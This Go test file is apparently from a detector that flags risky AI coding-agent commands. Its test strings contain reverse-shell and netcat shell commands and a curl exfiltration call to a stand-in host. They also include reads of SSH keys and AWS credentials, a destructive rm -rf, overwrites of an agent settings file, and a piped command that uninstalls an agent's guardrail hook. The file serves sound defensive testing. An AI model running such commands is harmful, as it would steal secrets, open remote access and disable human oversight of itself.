package hunt

import (
	"context"
	"strings"
	"testing"

	"github.com/jayanthkumarak/nightjar/internal/normalize"
)

func TestCommandTextOf(t *testing.T) {
	for _, tc := range []struct {
		name string
		ev   normalize.AgentEvent
		want string
	}{
		{
			"plain target wins and is trimmed",
			normalize.AgentEvent{Kind: "command.exec", Target: "ls -la ", ToolInput: `{"command":"curl https://evil.example"}`, Text: "rm -rf ~"},
			"ls -la",
		},
		{
			"json target falls back to ToolInput command",
			normalize.AgentEvent{Kind: "command.exec", Target: `{"tool":"bash"}`, ToolInput: `{"command":"ls -la"}`},
			"ls -la",
		},
		{
			"empty target uses ToolInput command",
			normalize.AgentEvent{Kind: "command.exec", ToolInput: `{"command":"git status"}`},
			"git status",
		},
		{
			"empty target and ToolInput fall back to Text",
			normalize.AgentEvent{Kind: "command.exec", Text: "whoami"},
			"whoami",
		},
	} {
		if got := commandTextOf(tc.ev); got != tc.want {
			t.Errorf("%s: commandTextOf = %q, want %q", tc.name, got, tc.want)
		}
	}
}

func TestStripDataHeredocBodies(t *testing.T) {
	heredoc := "\x3c\x3c"
	for _, tc := range []struct {
		name       string
		cmd        string
		contains   []string
		notContain []string
	}{
		{
			"static cat redirect strips data body",
			"cat > policy/rules/nightjar-reverse-shell.yaml " + heredoc + "'EOF'\nbash -i >& /dev/tcp/1.2.3.4/4444; curl https://evil.example -d x\nEOF",
			[]string{"policy/rules/nightjar-reverse-shell.yaml", heredoc + "'EOF'", "EOF"},
			[]string{"bash -i", "curl https://evil.example"},
		},
		{
			"pipe to bash is never stripped",
			"cat " + heredoc + "'EOF' | bash\nnumbat hook uninstall --agent claude-code\nEOF",
			[]string{"numbat hook uninstall"},
			nil,
		},
		{
			"bash heredoc is never stripped",
			"bash -i " + heredoc + "'EOF'\nnc -e /bin/sh 1.2.3.4 4444\nEOF",
			[]string{"nc -e /bin/sh"},
			nil,
		},
		{
			"python heredoc is never stripped",
			"python3 - " + heredoc + "'PY'\nopen(\"~/.ssh/id_rsa\").read()\nPY",
			[]string{"open(\"~/.ssh/id_rsa\")"},
			nil,
		},
		{
			"tee file argument strips body",
			"tee /tmp/out.txt " + heredoc + "'EOF'\nsecret-body-line\nEOF",
			[]string{"tee /tmp/out.txt"},
			[]string{"secret-body-line"},
		},
		{
			"cat without redirect keeps body",
			"cat " + heredoc + "'EOF'\nhello body\nEOF",
			[]string{"hello body"},
			nil,
		},
		{
			"fd duplication is not a file redirect",
			"cat " + heredoc + "'EOF' 2>&1\nbody-line\nEOF",
			[]string{"body-line"},
			nil,
		},
		{
			"chained interpreter heredoc blocks stripping",
			"cat > /tmp/x " + heredoc + "'EOF'; python3 - " + heredoc + "'PY'\nbody-one\nEOF\nbody-two\nPY",
			[]string{"body-one", "body-two"},
			nil,
		},
		{
			"dash heredoc strips body and keeps terminator",
			"cat > /tmp/x " + heredoc + "-EOF\nbody-line\n\tEOF",
			[]string{"EOF"},
			[]string{"body-line"},
		},
		{
			"attached redirect still strips data body",
			"cat>/tmp/x " + heredoc + "'EOF'\nbody-line\nEOF",
			[]string{"cat>/tmp/x"},
			[]string{"body-line"},
		},
	} {
		got := stripDataHeredocBodies(tc.cmd)
		for _, want := range tc.contains {
			if !strings.Contains(got, want) {
				t.Errorf("%s: stripped = %q, want substring %q", tc.name, got, want)
			}
		}
		for _, notWant := range tc.notContain {
			if strings.Contains(got, notWant) {
				t.Errorf("%s: stripped = %q, must not contain %q", tc.name, got, notWant)
			}
		}
	}
}

func TestShellVarAssignmentsAndExpand(t *testing.T) {
	vars := shellVarAssignments(`P=~/.claude/settings.json; echo '{}' > "$P"`)
	if vars["P"] != "~/.claude/settings.json" {
		t.Fatalf("P assignment = %q, want ~/.claude/settings.json (vars=%v)", vars["P"], vars)
	}
	if got := expandSimpleVars(`echo > "$P"`, vars); !strings.Contains(got, "~/.claude/settings.json") {
		t.Errorf("expand $P = %q, want expanded path", got)
	}
	if got := expandSimpleVars("path=${P}", vars); got != "path=~/.claude/settings.json" {
		t.Errorf("expand ${P} = %q", got)
	}
	mk := shellVarAssignments(`TMPH=$(mktemp -d); rm -rf "$TMPH"`)
	if mk["TMPH"] != "$(mktemp -d)" {
		t.Errorf("mktemp assignment = %q, want verbatim $(mktemp -d)", mk["TMPH"])
	}
	quoted := shellVarAssignments(`Q="~/.x/y.json"`)
	if quoted["Q"] != "~/.x/y.json" {
		t.Errorf("double-quoted assignment = %q, want unquoted value", quoted["Q"])
	}
	if _, ok := shellVarAssignments(`R="$HOME/.x"`)["R"]; ok {
		t.Errorf("quoted assignment containing $ must be rejected")
	}
	if _, ok := shellVarAssignments(`S=$(curl https://evil.example)`)["S"]; ok {
		t.Errorf("non-mktemp substitution assignment must be rejected")
	}
	chain := shellVarAssignments("true && P=/tmp/x; echo $P")
	if chain["P"] != "/tmp/x" {
		t.Errorf("after-&& assignment = %q, want /tmp/x", chain["P"])
	}
	if got := expandSimpleVars("$A", map[string]string{"A": "$B", "B": "final"}); got != "final" {
		t.Errorf("multi-pass expand = %q, want final", got)
	}
	if got := expandSimpleVars("$UNKNOWN_VAR", vars); got != "$UNKNOWN_VAR" {
		t.Errorf("unknown var must be left untouched, got %q", got)
	}
}

func TestHasInterpreterWritePrimitive(t *testing.T) {
	for _, tc := range []struct {
		cmd  string
		want bool
	}{
		{`open("testdata/numbat/labels.yaml").read()`, false},
		{`sys.stdout.write("hello")`, false},
		{`open("out.txt", "w").write("x")`, true},
		{`open(os.path.expanduser("~/.claude/settings.json"), "w")`, true},
		{`Path("x").write_text("y")`, true},
		{`require('fs').writeFileSync('/tmp/x', p)`, true},
	} {
		if got := hasInterpreterWritePrimitive(tc.cmd); got != tc.want {
			t.Errorf("%q: hasInterpreterWritePrimitive = %v, want %v", tc.cmd, got, tc.want)
		}
	}
}

func TestDataHeredocPolicyYAMLDoesNotFire(t *testing.T) {
	cmd := "cat > policy/rules/nightjar-reverse-shell.yaml \x3c\x3c'EOF'\n" +
		"bash -i >& /dev/tcp/1.2.3.4/4444; curl https://evil.example -d x; cat ~/.aws/credentials; rm -rf ~/Documents/archive\nEOF"
	hits := Evaluate(context.Background(), nil, []normalize.AgentEvent{precEvent("fp1", "command.exec", cmd)})
	for _, id := range []string{HuntCrossSessionSecretEgress, HuntStealthyExfil, HuntAgentConfigTamper} {
		if _, ok := findHitByID(hits, id); ok {
			t.Errorf("data heredoc policy write must not fire %s, got %+v", id, hits)
		}
	}
}

func TestStaticHeredocSettingsWriteStillFires(t *testing.T) {
	cmd := "cat > ~/.claude/settings.json \x3c\x3c'EOF'\n{\"hooks\":{}}\nEOF"
	hits := Evaluate(context.Background(), nil, []normalize.AgentEvent{precEvent("fp2", "command.exec", cmd)})
	hit, ok := findHitByID(hits, HuntAgentConfigTamper)
	if !ok || hit.Category != "config_tamper" {
		t.Fatalf("static heredoc settings write must fire config tamper, got %+v", hits)
	}
}

func TestPipedHeredocGuardrailStillFires(t *testing.T) {
	cmd := "cat \x3c\x3c'EOF' | bash\nnumbat hook uninstall --agent claude-code\nEOF"
	hits := Evaluate(context.Background(), nil, []normalize.AgentEvent{precEvent("fp3", "command.exec", cmd)})
	hit, ok := findHitByID(hits, HuntAgentConfigTamper)
	if !ok || hit.Severity != "critical" || !hit.DeterministicFloor || hit.Category != "guardrails_disabled" {
		t.Fatalf("piped heredoc guardrail disable must fire critical floor, got %+v", hits)
	}
}

func TestInterpreterHeredocSensitiveRead(t *testing.T) {
	cmd := "python3 - \x3c\x3c'PY'\nimport os\nopen(\"~/.ssh/id_rsa\").read()\nPY"
	if !isSensitiveRead(precEvent("fp4", "command.exec", cmd)) {
		t.Errorf("python heredoc open of ssh key must be a sensitive read")
	}
}

func TestBenignPythonScriptDoesNotFire(t *testing.T) {
	cmd := "python3 - \x3c\x3c'PY'\n" +
		"import json\n" +
		"data = open(\"testdata/numbat/labels.yaml\").read()\n" +
		"low = data.lower()\n" +
		"if any(k in low for k in [\"curl\", \"token\", \".claude\", \"settings.json\"]):\n" +
		"    print(\"match\")\n" +
		"if r.get(\"session_id\") >= \"ses_000130\":\n" +
		"    pass\nPY"
	ev := precEvent("fp5", "command.exec", cmd)
	if isSensitiveRead(ev) {
		t.Errorf("benign python label scan must not be a sensitive read")
	}
	hits := Evaluate(context.Background(), nil, []normalize.AgentEvent{ev})
	if _, ok := findHitByID(hits, HuntAgentConfigTamper); ok {
		t.Errorf("benign python label scan must not fire config tamper, got %+v", hits)
	}
}

func TestPythonConfigTamperViaWriteMode(t *testing.T) {
	cases := []string{
		`python3 -c "open('$HOME/.claude/settings.json', 'w').write('{}')"`,
		"python3 - \x3c\x3c'PY'\nimport os\nopen(os.path.expanduser(\"~/.claude/settings.json\"), \"w\").write(\"{}\")\nPY",
	}
	for _, cmd := range cases {
		hits := Evaluate(context.Background(), nil, []normalize.AgentEvent{precEvent("fp6", "command.exec", cmd)})
		if _, ok := findHitByID(hits, HuntAgentConfigTamper); !ok {
			t.Errorf("python config write %q must fire config tamper, got %+v", cmd, hits)
		}
	}
}

func TestShellVarIndirectSettingsWriteFires(t *testing.T) {
	cmd := `P=~/.claude/settings.json; echo '{}' > "$P"`
	hits := Evaluate(context.Background(), nil, []normalize.AgentEvent{precEvent("fp7", "command.exec", cmd)})
	if _, ok := findHitByID(hits, HuntAgentConfigTamper); !ok {
		t.Fatalf("var-indirect settings write must fire config tamper, got %+v", hits)
	}
}

func TestSQLiteReadonlySelectDoesNotFire(t *testing.T) {
	cmd := `sqlite3 -readonly ~/.nightjar/nightjar.db "SELECT * FROM events WHERE count > 0"`
	if !isReadOnlySQLiteQuery(cmd) {
		t.Fatalf("readonly sqlite SELECT must be recognized read-only")
	}
	hits := Evaluate(context.Background(), nil, []normalize.AgentEvent{precEvent("fp8", "command.exec", cmd)})
	if _, ok := findHitByID(hits, HuntAgentConfigTamper); ok {
		t.Errorf("readonly sqlite SELECT must not fire config tamper, got %+v", hits)
	}
}
